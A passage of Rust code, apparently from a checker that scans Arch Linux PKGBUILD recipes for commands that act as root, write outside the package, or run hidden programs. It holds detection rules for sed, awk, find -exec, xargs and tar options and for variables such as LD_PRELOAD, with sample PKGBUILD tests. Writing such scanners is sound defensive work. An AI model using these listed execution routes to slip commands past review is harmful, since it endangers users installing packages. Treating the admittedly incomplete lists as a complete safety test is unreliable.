                Some("tar" | "bsdtar" | "ar" | "gzip" | "gunzip" | "xz" | "unxz" | "zstd" | "unzip" | "convert" | "magick") => moves.push(((1..w.len()).filter(|i| !w[*i].starts_with('-') && !matches!(w[i - 1], "-C" | "--directory" | "--cd" | "-d")).map(|i| self.way(at, w[i])).collect(), "*".into(), false, false)),
                _ => {}
            }
        }
        // What would be fine as a program may well be anywhere.
        let odd: Vec<Option<String>> = trail.said.iter().map(|s| s.unfit(false)).collect();
        let mut i = 0;
        while let Some((p, id)) = trail.lies.get(i).cloned() {
            i += 1;
            for (from, to, folder, same) in &moves { for q in from {
                if self.is_over() { return Some("?".into()); }
                if odd[id].is_none() && !q.contains('*') && !p.contains('*') && to.contains('*') && p.match_indices('/').map(|m| m.0).chain([p.len()]).any(|k| *q == p[..k]) && is_astray(to) { return Some(format!("> {to}")); }
                if odd[id].is_none() && (q.contains('*') || p.contains('*') || to.contains('*')) { continue; }
                // It, or a folder that it's in.
                for k in p.match_indices('/').map(|m| m.0).chain([p.len()]).filter(|k| may(q, &p[..*k])) {
                    if to == "*" && odd[id].is_some() { return odd[id].clone(); }
                    let (name, rest) = (base(&p[..k]), &p[k..]);
                    let sure = *same && rest.is_empty() && !q.contains('*') && !p.contains('*');
                    if *same && let Some(w) = trail.put(format!("{to}/{name}{rest}"), id, sure) { return Some(w); }
                    if (!folder || !rest.is_empty()) && let Some(w) = trail.put(format!("{to}{rest}"), id, sure) { return Some(w); }
                }
            } }
        }
        None
    }
    /// Where a command puts a file that's the recipe's own.
    fn places(&self, c: &Command, at: &str, ours: &HashSet<String>) -> Vec<String> {
        let mut v: Vec<String> = if self.is_ours(c, at, ours) { written(c).into_iter().filter(|t| !t.1).map(|t| self.at(at, t.0)).filter(|t| is_start(t)).collect() } else { vec![] };
        if let Some((from, to, folder)) = copied(&c.words) && from.iter().all(|f| ours.contains(&self.at(at, f))) {
            let to = self.at(at, to);
            v.extend(from.iter().map(|f| format!("{to}/{}", self.at(at, f).rsplit('/').next().unwrap_or(""))));
            if !folder { v.push(to); }
        }
        // Whatever's in there isn't known.
        v.retain(|p| !p.contains("$()"));
        v
    }
    /// Whether nothing but the recipe's own words comes out of a command.
    fn is_ours(&self, c: &Command, at: &str, ours: &HashSet<String>) -> bool {
        let given = || c.text.is_some() || c.input.as_ref().is_some_and(|f| ours.contains(&self.at(at, f))) || c.from.as_ref().is_some_and(|f| self.is_ours(f, at, ours));
        let all = |f: &[&str]| if f.is_empty() { given() } else { f.iter().all(|f| if ["-", "/dev/stdin", "/dev/fd/0"].contains(f) { given() } else { ours.contains(&self.at(at, f)) }) };
        let w: Vec<&str> = c.words.iter().map(String::as_str).collect();
        match w.first() {
            Some(&"echo" | &"printf") => !w.iter().any(|w| w.contains("$()")),
            Some(&"cat") => all(&w[1..].iter().copied().filter(|w| *w == "-" || !w.starts_with('-')).collect::<Vec<_>>()),
            Some(&"sed") => edit(&w, self).is_some_and(|e| !e.place && all(&e.files)),
            Some(&"tee" | &"install" | &"cp") => given(),
            _ => false,
        }
    }
    /// All that a command has to say.
    fn said(&self, c: &Command) -> String { plainly(&c.words.iter().map(String::as_str).chain(c.text.and_then(|t| self.texts.get(t)).map(String::as_str)).collect::<Vec<_>>().join("\n")) + "\n" + &c.from.as_ref().map_or(String::new(), |f| self.said(f)) }

    /// What pacman would do as root that a program doesn't need once it's there. Only what's known to be harmless isn't.
    fn roots(&self, c: &Command, deep: u8) -> Option<String> {
        if deep > 4 || self.is_over() { return Some("?".into()); }
        if let Some((t, _)) = written(c).iter().find(|t| t.0 != "/dev/null") { return Some(format!("> {t}")); }
        let first = c.words.first()?.as_str();
        if first.is_empty() { return Some("?".into()); }
        if self.all.contains_key(first) { return None; }
        if let Some(n) = first.strip_prefix('$').map(|n| n.trim_matches(['{', '}'])) {
            if let Some(x) = self.without(n, c).and_then(|c| self.roots(&c, deep + 1)) { return Some(x); }
            return match self.sets.get(n) {
                Some(v) if v.iter().all(|v| matches!(v.split_whitespace().next(), Some("echo" | "printf"))) => None,
                _ => Some(first.into()),
            };
        }
        if let Some(x) = self.turns(c, true, &|c| self.roots(c, deep + 1)) { return Some(x); }
        // As they'll be. One that isn't known has a `$` left.
        let w: Vec<String> = c.words.iter().map(|w| self.full(w, 0)).collect();
        let w: Vec<&str> = w.iter().map(String::as_str).collect();
        let (options, rest): (Vec<&str>, Vec<&str>) = w[1..].iter().partition(|w| w.starts_with('-') || first == "set" && w.starts_with('+'));
        let known = || !w.iter().any(|w| w.contains('$'));
        let only = |o: &[&str]| options.iter().all(|x| o.contains(x));
        // A name, and nothing that would be a file.
        let name = |n: &&str| n.bytes().all(|b| b.is_ascii_alphanumeric() || b"._-@".contains(&b));
        let at = |d: &[&str]| rest.iter().all(|p| !format!("{p}/").contains("/../") && !p.contains(['*', '?', '[', '{']) && d.iter().any(|d| p.len() > d.len() && p.starts_with(d)));
        let fine = match first {
            "printf" => !options.iter().any(|o| o.starts_with("-v")),
            "local" | "declare" | "read" | "readonly" => sets_only(first, &w[1..]) && !options.iter().any(|o| o.contains('x')),
            "export" => rest.iter().all(|w| w.starts_with("LC_") || w.starts_with("LANG")),
            "set" => only(&["-e", "+e", "-u", "+u", "-f"]) && rest.is_empty(),
            "sort" => options.iter().all(|o| !o.starts_with("--co") && !o.starts_with("--o") && (o.starts_with("--") || !o.contains(['o', 'T']))) && !rest.iter().any(|w| w.contains('$')),
            x if LOOKS.contains(&x) => true,
            "command" => w.get(1) == Some(&"-v"),
            "unshare" => w[1..] == ["--user", "true"],
            "sed" => edit(&c.words.iter().map(String::as_str).collect::<Vec<_>>(), self).is_some_and(|e| !e.place),
            "awk" => only_reads(&c.words.iter().map(String::as_str).collect::<Vec<_>>()),
            "pacman" => w.get(1).is_some_and(|w| w.starts_with("-Q") || w.starts_with("-T")),
            _ if !known() => false,
            // The system learns of what's new.
            "update-desktop-database" | "gtk-update-icon-cache" | "update-mime-database" | "glib-compile-schemas" | "fc-cache" => options.iter().all(|o| !o.starts_with("--targetdir")) && (rest.iter().all(|p| ["usr/share/icons/hicolor", "/usr/share/icons/hicolor", "/usr/share/icons/hicolor/", "usr/share/mime", "/usr/share/mime", "/usr/share/applications", "usr/share/applications", "/usr/share/glib-2.0/schemas", "/usr/share/glib-2.0/schemas/"].contains(p)) || at(&["/usr/share/icons/", "/usr/share/fonts/"])),
            "xdg-icon-resource" => rest == ["forceupdate"],
            "ldconfig" => w.len() == 1,
            // It only ever takes something away from a program.
            "apparmor_parser" => only(&["-r", "-R", "-a", "-T", "-W", "-q", "--replace", "--remove"]) && at(&["/etc/apparmor.d/"]),
            "udevadm" => w[1..].iter().all(|w| ["control", "trigger", "settle", "--reload", "--reload-rules", "-R"].contains(w) || w.starts_with("--subsystem-match=") || w.starts_with("--action=") || w.starts_with("--attr-match=")),
            // What the makers' own package brings for them.
            "systemd-sysusers" | "systemd-tmpfiles" => only(&["--create"]) && !rest.is_empty() && rest.iter().all(name),
            "systemctl" => only(&["-q", "--quiet", "--now", "--no-block", "--system"]) && rest.split_first().is_some_and(|(v, u)| ["daemon-reload", "enable", "disable", "start", "stop", "restart", "try-restart", "reload", "is-active", "is-enabled", "preset"].contains(v) && u.iter().all(name)),
            "killall" => only(&["-q", "-w", "-9", "-TERM", "-KILL", "-15", "-e"]) && rest.iter().all(name),
            "groupadd" | "groupdel" => only(&["-r", "-f", "--system", "--force"]) && rest.len() == 1 && rest.iter().all(name),
            "userdel" => options.is_empty() && rest.len() == 1 && rest[0] != "root" && rest.iter().all(name),
            // Within the program's own folder, or a name for it.
            "rm" | "rmdir" | "unlink" => only(&["-r", "-f", "-rf", "-fr"]) && at(&["/opt/"]),
            "mkdir" => only(&["-p"]) && at(&["/opt/"]),
            "chown" | "chgrp" => only(&["-R", "-h"]) && rest.len() > 1 && ["root", "root:root", "root.root", ":root", "0", "0:0"].contains(&rest[0]) && { let r = &rest[1..]; r.iter().all(|p| p.len() > 5 && p.starts_with("/opt/") && !format!("{p}/").contains("/../")) },
            // The part of a browser that has to be root's, as its makers have it.
            "chmod" => only(&["-R"]) && rest.split_first().is_some_and(|(m, p)| {
                let own = !p.is_empty() && p.iter().all(|p| p.len() > 5 && p.starts_with("/opt/") && !format!("{p}/").contains("/../") && !p.contains(['*', '?', '[', '{']));
                let root = matches!(*m, "4755" | "u+s" | "04755") && options.is_empty() && p.iter().all(|p| p.ends_with("/chrome-sandbox"));
                own && (root || matches!(*m, "755" | "0755" | "644" | "0644" | "+x" | "a+x" | "u+x"))
            }),
            _ => false,
        };
        (!fine).then(|| format!("{first} {}", w[1..].join(" ")))
    }
    /// What a command does that packing doesn't take.
    fn wrong(&self, c: &Command, at: &str, ours: &HashSet<String>, deep: u8) -> Option<String> {
        if deep > 8 || self.is_over() { return Some("?".into()); }
        let w: Vec<&str> = c.words.iter().map(String::as_str).collect();
        for (t, _) in written(c) {
            let p = self.at(at, t);
            if is_harmless(&p) { continue; }
            // A script that starts it. It's only known what's in there if the recipe says it, or has it beside.
            if p.ends_with(".install") || !ours.contains(&p) || !self.is_ours(c, at, ours) { return Some(format!("> {t}")); }
            let Some(said) = self.says(c) else { return Some(format!("> {t}")) };
            if let Some(w) = alters(&said).or_else(|| HOOKS.iter().find(|h| said.contains(**h)).map(|h| h.to_string())) { return Some(format!("{t}: {w}")); }
        }
        let first = *w.first()?;
        if first.is_empty() { return Some("?".into()); }
        if self.all.contains_key(first) { return None; }
        // One that a variable has, whichever that is.
        if let Some(n) = first.strip_prefix('$').map(|n| n.trim_matches(['{', '}'])) && let Some(v) = self.sets.get(n) {
            if let Some(x) = self.without(n, c).and_then(|c| self.wrong(&c, at, ours, deep + 1)) { return Some(x); }
            const SETS: [&str; 10] = ["local", "declare", "export", "read", "unset", "test", "[", "set", "shopt", "cd"];
            return v.iter().find_map(|v| if v.trim().is_empty() || v.starts_with('$') || SETS.contains(&v.split_whitespace().next().unwrap_or("")) { Some(first.into()) } else { self.wrong(&Command { words: v.split_whitespace().map(str::to_owned).chain(c.words[1..].iter().cloned()).collect(), loose: c.loose.clone(), wild: c.wild.clone(), sure: c.sure.clone(), ..Default::default() }, at, ours, deep + 1) });
        }
        if !TOOLS.contains(&first) {
            return Some(first.into());
        }
        // Those with an option that runs something or writes elsewhere.
        if let Some(x) = self.turns(c, false, &|c| self.wrong(c, at, ours, deep + 1)) { return Some(x); }
        let within = |i: usize| self.wrong(&Command { words: c.words[i..].to_vec(), loose: c.loose.clone(), wild: c.wild.clone(), sure: c.sure.clone(), settled: c.settled, ..Default::default() }, at, ours, deep + 1);
        let bad = |w: &str| Some(format!("{first} {w}"));
        match first {
            "sed" => {
                let Some(e) = edit(&w, self) else { return bad("?") };
                if !e.place { return None; }
                if e.files.is_empty() { return bad(""); }
                for f in &e.files { let p = self.at(at, f); if !is_harmless(&p) && !ours.contains(&p) || e.scripts.iter().any(|s| alters(s).is_some()) { return bad(f); } }
            }
            // They set a variable that's written somewhere else, or let one stand for another.
            "printf" => if let Some(o) = w.get(1).filter(|w| w.starts_with("-v")) { return bad(o); },
            "local" | "declare" | "export" | "readonly" | "read" => if !sets_only(first, &w[1..]) { return bad(&w[1..].join(" ")); },
            "set" => if let Some(o) = w[1..].iter().find(|w| !matches!(**w, "-e" | "+e" | "-u" | "+u" | "-f" | "+f" | "-o" | "+o" | "pipefail" | "-eu" | "-euo")) { return bad(o); },
            "shopt" => if let Some(o) = w[1..].iter().find(|w| !matches!(**w, "-s" | "-u" | "-q" | "nullglob" | "extglob" | "dotglob" | "globstar" | "nocaseglob" | "failglob")) { return bad(o); },
            "desktop-file-edit" | "desktop-file-install" => if let Some(x) = w.iter().find_map(|w| Trail::default().starts(&plainly(w.split_once('=').map_or(w, |w| w.1)))) { return Some(x); },
            "awk" => if !only_reads(&w) { return bad("?"); },
            "tar" | "bsdtar" => if let Some(o) = runs(&w) { return bad(o); },
            "install" => if let Some(o) = w.iter().find(|w| w.starts_with("--strip-")) { return bad(o); },
            "sort" => if let Some(o) = w.iter().find(|w| w.starts_with("--co") || w.starts_with("--o") || w.starts_with('-') && !w.starts_with("--") && w.contains('o')) { return bad(o); },
            "xargs" => {
                let (i, put) = match given(&w) { Ok(x) => x, Err(o) => return bad(o) };
                let Some(x) = w.get(i) else { return None };
                // A command that's put together from what it's given, or one that may get its options from there. Names that `find` gives start with a path.
                let paths = c.from.as_ref().is_some_and(|f| f.words.first().is_some_and(|w| w == "find") && !f.words.iter().any(|w| w.contains("print")));
                if put.is_some_and(|p| p.is_empty() || x.contains(p)) || !paths && ["sed", "awk", "tar", "bsdtar", "sort", "install", "find", "xargs"].contains(x) { return bad(x); }
                return within(i);
            }
            // What it's to run would be in another word.
            "find" if ["-exec", "-execdir", "-ok", "-okdir"].contains(w.last()?) => return bad("-exec"),
            "find" => for i in 1..w.len() {
                if w[i].starts_with("-fprint") || w[i] == "-fls" { return bad(w[i]); }
                if !matches!(w[i - 1], "-exec" | "-execdir" | "-ok" | "-okdir") { continue; }
                if matches!(w[i], "sh" | "bash") && w.get(i + 1) == Some(&"-c") { if let Some(x) = w.get(i + 2).map_or(Some("sh".into()), |s| Script::read(&plainly(s)).map_or(Some("sh".into()), |s| s.changes(&[], &mut Trail::default(), false))) { return Some(x); } }
                else if let Some(x) = within(i) { return Some(x); }
            },
            _ => {}
        }
        None
    }
}
/// The names in something that's calculated.
fn names(s: &str) -> Vec<String> { s.split(|c: char| !c.is_ascii_alphanumeric() && c != '_').filter(|w| w.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_')).map(str::to_owned).collect() }
/// A variable that the shell itself has nothing in, so that there's nothing in one that's never set. Its own are in capitals.
fn is_nothing(name: &str) -> bool { name != "_" && !name.is_empty() && name.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_') && !name.bytes().any(|b| b.is_ascii_uppercase()) }
/// Variables that change what a shell or a program does. A list of all there are would be better, but nobody has one.
fn steers(n: &str) -> bool {
    ["pkgdir", "srcdir", "startdir", "PATH", "ENV", "PS4", "HOME", "SHELL", "CARCH", "CHOST", "GLOBIGNORE", "PACMAN", "PACKAGER", "OPTIONS", "STRIP", "LIBRARY", "GZIP", "TMPDIR", "FCEDIT", "EXECIGNORE", "FUNCNEST", "INTEGRITY_CHECK", "GPGKEY"].contains(&n)
        || ["LD_", "BASH", "GIT_", "PKG", "SRC", "BUILD", "MAKEPKG", "COMPRESS", "DLAGENTS", "VCS", "XZ_", "ZSTD_CLEVEL", "MAGICK_", "FAKE", "LOGDEST", "DEBUG_", "DBG", "STRIP_", "GCONV", "PERL", "PYTHON"].iter().any(|b| n.starts_with(b))
        || ["_OPTIONS", "_OPT", "_OPTS", "_DIRS", "_TARGETS"].iter().any(|e| n.ends_with(e)) && !n.starts_with('_') || ["tidy_", "lint_", "packaging_", "build_options", "splitpkg_", "pkgbuild_", "known_"].iter().any(|b| n.starts_with(b))
}
/// Whether a text has that variable in it.
fn uses(s: &str, name: &str) -> bool { s.match_indices(name).any(|(i, _)| (s[..i].ends_with('$') || s[..i].ends_with("${")) && !s[i + name.len()..].starts_with(|c: char| c.is_ascii_alphanumeric() || c == '_')) }
/// A script that starts the program, where those belong.
fn is_start(p: &str) -> bool { ["$pkgdir/usr/bin/", "$srcdir/usr/bin/"].iter().any(|d| p.strip_prefix(d).is_some_and(|n| !n.is_empty() && !n.contains('/'))) || p.strip_prefix("$srcdir/").is_some_and(|n| n.ends_with(".sh") && !n.contains('/')) }
/// Whatever a command writes what it was given or says itself to. True if there was something in it before.
fn written(c: &Command) -> Vec<(&str, bool)> {
    let mut v: Vec<(&str, bool)> = c.to.iter().map(|t| (t.as_str(), false)).chain(c.more.iter().map(|t| (t.as_str(), true))).collect();
    let w = &c.words;
    match w.first().map(String::as_str) {
        Some("tee") => { let more = w.iter().any(|w| w == "--append" || w.starts_with("-a")); v.extend(w[1..].iter().filter(|f| !f.starts_with('-')).map(|f| (f.as_str(), more))); }
        Some("install" | "cp") if w.iter().any(|w| w.starts_with("/dev/")) => v.push((copied(w).filter(|c| !c.2 && c.0.len() == 1).map_or("?", |c| c.1), false)),
        _ => {}
    }
    v
}
/// Which files are copied where, and whether that's a folder for sure.
fn copied(w: &[String]) -> Option<(Vec<&str>, &str, bool)> {
    if !matches!(w.first()?.as_str(), "install" | "cp" | "mv") { return None; }
    let (mut v, mut folder, mut i) = (vec![], None, 1);
    while i < w.len() {
        let o = w[i].as_str();
        if let Some(d) = o.strip_prefix("--target-directory=") { folder = Some(d); }
        else if o == "--target-directory" { i += 1; folder = Some(w.get(i)?.as_str()); }
        else if o.starts_with('-') && !o.starts_with("--") && o.len() > 1 {
            // The first letter that wants something has what's behind it, or the next word.
            if let Some(k) = o.find(['t', 'm', 'o', 'g', 'S']).filter(|_| w[0] == "install" || o.contains('t')) {
                let v = if k + 1 < o.len() { &o[k + 1..] } else { i += 1; w.get(i)?.as_str() };
                if o.as_bytes()[k] == b't' { folder = Some(v); }
            }
            if w[0] == "install" && o.contains('d') { return None; }
        } else if !o.starts_with("--") { v.push(o); }
        i += 1;
    }
    let to = match folder { Some(d) => d, None => v.pop()? };
    (!v.is_empty()).then_some((v, to, folder.is_some() || to.ends_with('/')))
}

/// What a `sed` is told. None if it's told to run something or to write files, or isn't understood.
struct Edit<'a> { scripts: Vec<&'a str>, files: Vec<&'a str>, place: bool }
fn edit<'a>(w: &[&'a str], all: &Script) -> Option<Edit<'a>> {
    let (mut e, mut rest, mut i) = (Edit { scripts: vec![], files: vec![], place: false }, vec![], 1);
    while i < w.len() {
        match w[i] {
            "--expression" => { i += 1; e.scripts.push(w.get(i)?); }
            "--quiet" | "--silent" | "--regexp-extended" | "--separate" | "--null-data" | "--posix" | "--follow-symlinks" => {}
            o if o.starts_with("--") => if let Some(s) = o.strip_prefix("--expression=") { e.scripts.push(s); } else if o == "--in-place" || o.starts_with("--in-place=") { e.place = true; } else { return None; },
            o if o.starts_with('-') && o.len() > 1 => {
                let k = o.find('i');
                e.place |= k.is_some();
                let o = &o[1..k.unwrap_or(o.len())];
                match o.find(['e', 'f', 'l']) { Some(k) if o.as_bytes()[k] == b'e' => if k + 1 < o.len() { e.scripts.push(&o[k + 1..]); } else { i += 1; e.scripts.push(w.get(i)?); }, Some(_) => return None, None => {} }
            }
            o => rest.push(o),
        }
        i += 1;
    }
    if e.scripts.is_empty() { if rest.is_empty() { return None; } e.scripts.push(rest.remove(0)); }
    e.files = rest;
    // Each goes on in the next.
    only_edits(&e.scripts.join("\n"), all).then_some(e)
}
/// Whether a script for `sed` does nothing but edit. It could run commands too, and write to any file.
fn only_edits(s: &str, all: &Script) -> bool {
    // A variable may stand where it's only text, if it's known and has nothing in it that ends that.
    let (mut t, mut values) = (String::new(), vec![]);
    let mut rest = s;
    while let Some((a, b)) = rest.split_once('$') {
        let n = if let Some(b) = b.strip_prefix('{') { b.find('}').map_or(b.len(), |i| i + 2) } else if b.starts_with("()") { 2 } else { b.find(|c: char| !c.is_ascii_alphanumeric() && c != '_').unwrap_or(b.len()).max(1) };
        let Some(v) = b.get(..n).and_then(|v| all.texts_of(v)) else { return false };
        values.push(v);
        t = t + a + "\x05";
        rest = &b[n..];
    }
    t += &plainly(rest);
    let t = plainly(&t);
    let next = std::cell::Cell::new(0);
    // One of them, within something that ends with this.
    let fits = |end: u8| { let v = values.get(next.get()); next.set(next.get() + 1); v.is_some_and(|v| !v.iter().any(|v| v.as_bytes().contains(&end))) };
    let b = t.as_bytes();
    let at = |i: usize| b.get(i).copied().unwrap_or(0);
    // Behind the next one of these.
    let past = |mut i: usize, end: u8, search: bool| loop { match at(i) { 0 => return None, 5 => { if !fits(end) { return None; } i += 1; } b'\\' => i += if at(i + 1) == 5 { 1 } else { 2 }, c if c == end => return Some(i + 1), b'[' if search => { i += 1 + usize::from(at(i + 1) == b'^'); i += 1; while at(i) != b']' { if at(i) == 0 || at(i) == 5 && !fits(b']') { return None; } i += 1; } } _ => i += 1 } };
    let line = |mut i: usize| { while !matches!(at(i), 0 | b'\n') { if at(i) == 5 && !fits(b'\n') { return None; } i += if at(i) == b'\\' && at(i + 1) != 5 { 2 } else { 1 }; } Some(i) };
    let mut i = 0;
    let mut one = || -> Option<bool> {
        while matches!(at(i), b' ' | b'\t' | b'\n' | b';' | b'}') { i += 1; }
        if i >= b.len() { return Some(false); }
        // Where it applies.
        loop {
            match at(i) {
                b'0'..=b'9' | b'$' | b',' | b'+' | b'~' | b' ' | b'!' => i += 1,
                b'/' => i = past(i + 1, b'/', true)?, b'\\' => i = past(i + 2, at(i + 1), true)?,
                b'I' | b'M' if i > 0 && at(i - 1) != b' ' => i += 1,
                _ => break,
            }
        }
        let c = at(i);
        i += 1;
        match c {
            b'{' | b'd' | b'D' | b'p' | b'P' | b'g' | b'G' | b'h' | b'H' | b'x' | b'n' | b'N' | b'=' | b'z' | b'l' | b'q' | b'Q' => {}
            b's' | b'y' => { let d = at(i); i = past(past(i + 1, d, c == b's')?, d, false)?; if c == b's' { while matches!(at(i), b'g' | b'p' | b'i' | b'I' | b'm' | b'M' | b'0'..=b'9') { i += 1; } } if !matches!(at(i), 0 | b' ' | b'\t' | b'\n' | b';' | b'}') { return None; } }
            b'a' | b'i' | b'c' | b':' | b'b' | b't' | b'T' | b'#' | b'r' => i = line(i)?,
            _ => return None,
        }
        Some(true)
    };
    loop { match one() { Some(true) => {} Some(false) => return true, None => return false } }
}
/// Whether an `awk` only looks at things.
fn only_reads(w: &[&str]) -> bool {
    let mut i = 1;
    while let Some(o) = w.get(i).filter(|o| o.starts_with('-') && o.len() > 1) { match o.as_bytes()[1] { b'F' | b'v' => i += if o.len() == 2 { 2 } else { 1 }, _ => return false } }
    w.get(i).is_some_and(|p| { if p.contains('$') { return false; } let p = p.replace("||", ""); !p.contains("system") && !p.contains('|') && !p.contains("getline") && !p.contains('@') && !(p.contains("print") && p.contains('>')) })
}
/// With a `*` for every variable that's still in there.
fn gaps(s: &str) -> String {
    let (mut out, mut c) = (String::new(), s.chars().peekable());
    while let Some(x) = c.next() {
        if x != '$' { out.push(x); continue; }
        out.push('*');
        if !matches!(c.peek(), Some('{' | '(')) { while c.next_if(|c| c.is_ascii_alphanumeric() || *c == '_').is_some() {} continue; }
        let mut deep = 0;
        for x in c.by_ref() { match x { '{' | '(' => deep += 1, '}' | ')' => deep -= 1, _ => {} } if deep == 0 { break; } }
    }
    out
}
/// Where the command begins that an `xargs` runs, and what's replaced in it. Or the option that isn't known: everything after one could be anything.
fn given<'a>(w: &[&'a str]) -> Result<(usize, Option<&'a str>), &'a str> {
    let (mut i, mut put) = (1, None);
    while let Some(o) = w.get(i).copied().filter(|o| o.starts_with('-')) {
        i += 1;
        if o == "--" { break; }
        if let Some(l) = o.strip_prefix("--") {
            match l.split_once('=') {
                None if ["null", "no-run-if-empty", "verbose", "exit"].contains(&l) => {}
                None if ["max-args", "max-procs", "max-chars", "delimiter"].contains(&l) => i += 1,
                Some(("max-args" | "max-procs" | "max-chars" | "max-lines" | "delimiter", _)) => {}
                Some(("replace", p)) => put = Some(p),
                _ => return Err(o),
            }
            continue;
        }
        // Several in one, until the first that wants something: that has the rest, or the next word.
        let Some(k) = o[1..].find(|c| !"0rtx".contains(c)).map(|k| k + 1) else { if o.len() == 1 { return Err(o); } continue };
        let Some(rest) = o.get(k + 1..).filter(|_| "InPdLs".contains(&o[k..k + 1])) else { return Err(o) };
        let v = if rest.is_empty() { i += 1; w.get(i - 1).copied().ok_or(o)? } else { rest };
        if o.as_bytes()[k] == b'I' { put = Some(v); }
    }
    Ok((i, put))
}
/// What has a `tar` run something else.
fn runs<'a>(w: &[&'a str]) -> Option<&'a str> {
    const FINE: [&str; 28] = ["extract", "file", "directory", "strip-components", "exclude", "include", "wildcards", "no-wildcards", "anchored", "no-anchored", "gzip", "xz", "zstd", "bzip2", "auto-compress", "verbose", "overwrite", "keep-old-files", "same-owner", "no-same-owner", "same-permissions", "no-same-permissions", "preserve-permissions", "warning", "numeric-owner", "list", "xattrs", "acls"];
    let packer = |p: Option<&&str>| p.is_some_and(|p| ["zstd", "unzstd", "zstdmt", "xz", "unxz", "gzip", "gunzip", "pigz", "bzip2", "lz4"].contains(&p.split_whitespace().next().unwrap_or("")));
    let mut i = 1;
    while i < w.len() {
        let o = w[i];
        if let Some(l) = o.strip_prefix("--") { if !l.is_empty() && !FINE.contains(&l.split('=').next().unwrap_or("")) { return Some(o); } }
        else if o.starts_with('-') || i == 1 {
            // The first letter that wants something has the rest.
            match o.find(['I', 'F', 'f', 'C', 'b', 'g', 'T', 'X', 's']) { Some(k) if o.as_bytes()[k] == b'F' => return Some(o), Some(k) if o.as_bytes()[k] == b'I' => { let rest = &o[k + 1..]; if !packer(if rest.is_empty() { w.get(i + 1) } else { Some(&rest) }) { return Some(o); } } _ => {} }
        }
        i += 1;
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    fn of(build: &str, more: &[(&str, &str)]) -> Option<String> { changes(&[("PKGBUILD", build)].iter().chain(more).map(|f| (f.0.to_owned(), f.1.as_bytes().to_vec())).collect::<Vec<_>>()) }
    /// With this in its `package`, and a start script beside it.
    fn with(s: &str) -> Option<String> { of(&format!("pkgname=a\ndepends=('git' perl \"python\" # for patch\n curl)\npackage() {{\n  cd \"$srcdir\"\n{s}\n}}\n"), &[("a.sh", "#!/bin/sh\nexec /opt/a/a \"$@\"\n"), ("a.install", "post_install() {\n  :\n}\n")]) }

    /// As they were in December 2026, without what doesn't matter.
    const PLAIN: &str = r#"
# Maintainer: NourEddineX
pkgname=localsend-bin
pkgver=1.19.1
url=https://github.com/localsend/localsend
depends=(fuse2 xdg-user-dirs libayatana-appindicator libayatana-indicator)
source_x86_64=("${url}/releases/download/v${pkgver}/LocalSend-${pkgver}-linux-x86-64.deb")
if [[ $CARCH == aarch64 ]]; then
	_pkgdesktop="localsend_app.desktop"
else
	_pkgdesktop="org.localsend.localsend_app.desktop"
fi
prepare() {
	tar -xf data.tar.zst
}
build() {
	sed -i -E \
		"s|Exec=localsend_app|Exec=localsend|" \
		"${srcdir}/usr/share/applications/${_pkgdesktop}"
	# Adjust .desktop to have it point to the correct icon
	sed -i -E 's/^Icon=.+/Icon=localsend/' "${srcdir}/usr/share/applications/x.desktop"
}
package() {
	install -dm644 "${pkgdir}/usr/share/icons/"
	for res in "128x128" "256x256"; do
		mv "${pkgdir}/usr/share/icons/hicolor/${res}/apps/localsend_app.png" "${pkgdir}/usr/share/icons/hicolor/${res}/apps/localsend.png"
	done
	cp -a "${srcdir}/opt/localsend_app/." "${pkgdir}/opt/${pkgname%-*}"
	ln -s \
		"/opt/${pkgname%-*}/${pkgname%-*}" \
		"${pkgdir}/usr/bin/${pkgname%-*}"
}
"#;
    const REMOTE: &str = r#"
pkgname=chrome-remote-desktop
source=("${pkgname}-${pkgver}.deb::https://dl.google.com/linux/x.deb" "pamrule" "crd" "xorg-binary-path.patch")
latestver() {
  curl -qs https://dl.google.com/Packages | awk '/^Version:/{print $2}' | sort -V | tail -1
}
prepare() {
  cd "${srcdir}"
  bsdtar -xf data.tar.xz -C .
  rm -rf "${srcdir}/etc/cron.daily"
  patch -Np1 -i "${srcdir}/xorg-binary-path.patch"
}
package() {
  install -Dm644 /dev/stdin "${pkgdir}/usr/lib/sysusers.d/${pkgname}.conf" <<END
g ${pkgname} -
END
  for _file in $(find "${pkgdir}/etc/opt/chrome/native-messaging-hosts" -type f); do
    local _filename=$(basename ${_file})
    if [[ ! -f "/etc/chromium/native-messaging-hosts/${_filename}" ]]; then
      ln -s "/etc/opt/chrome/native-messaging-hosts/${_filename}" "${pkgdir}/etc/chromium/native-messaging-hosts/${_filename}"
    fi
  done
}
"#;
    const MEETING: &str = r#"
_pkgname=wemeet
pkgname=$_pkgname-bin
depends=(
    bash
    libpulse # 无 pulseaudio 无法连接到系统音频
)
prepare() {
    pushd usr/share/applications
    sed -i 's|^Exec=.*|Exec=wemeet %u|g;s|^Icon=.*|Icon=wemeet|g' ${_pkgname}app.desktop
    popd
    find modules/ -type f -name '*.so' | xargs -I {} patchelf --set-rpath '$ORIGIN:/usr/lib/wemeet' {}
}
build() {
    local -a openssl_args
    read -ra openssl_args < <(pkgconf --libs openssl)
    "${CC:-cc}" $CFLAGS -Wall -fPIC -shared -o libwemeetwrap.so wrap.c "${openssl_args[@]}" -ldl $LDFLAGS
}
package() { cp -r usr "$pkgdir"; }
"#;
    #[test]
    fn what_was_found_by_name() {
        assert_eq!(of(PLAIN, &[]), None);
        let patch = "--- a/opt/google/chrome-remote-desktop/chrome-remote-desktop\n+++ b/opt/google/chrome-remote-desktop/chrome-remote-desktop\n@@ -1 +1 @@\n-a\n+b\n";
        let named = REMOTE.replace("latestver", "_latestver").replace("usr/lib/sysusers.d/${pkgname}.conf", "usr/share/doc/${pkgname}/x.conf");
        assert_eq!(of(&named, &[("xorg-binary-path.patch", patch)]).as_deref(), Some("patch"));
        // Each reason by itself is enough.
        let mended = named.replace("  patch -Np1 -i \"${srcdir}/xorg-binary-path.patch\"\n", "");
        assert_eq!(of(&mended, &[]), None);
        assert_eq!(of(&mended, &[("xorg-binary-path.patch", patch)]).as_deref(), Some("xorg-binary-path.patch"));
        assert!(of(MEETING, &[]).is_some_and(|w| w == "pkgconf" || w == "${CC:-cc}"));
        let only = |s: &str, f: &[(&str, &str)]| of(&format!("pkgname=wemeet-bin\npackage() {{\n  {s}\n}}\n"), f);
        assert_eq!(only("install -Dm755 wemeet.sh \"$pkgdir/usr/bin/wemeet\"", &[("wemeet.sh", "#!/bin/bash\nexport LD_PRELOAD=/usr/lib/wemeet/libwemeetwrap.so\nexec wemeetapp\n")]).as_deref(), Some("wemeet.sh: LD_PRELOAD"));
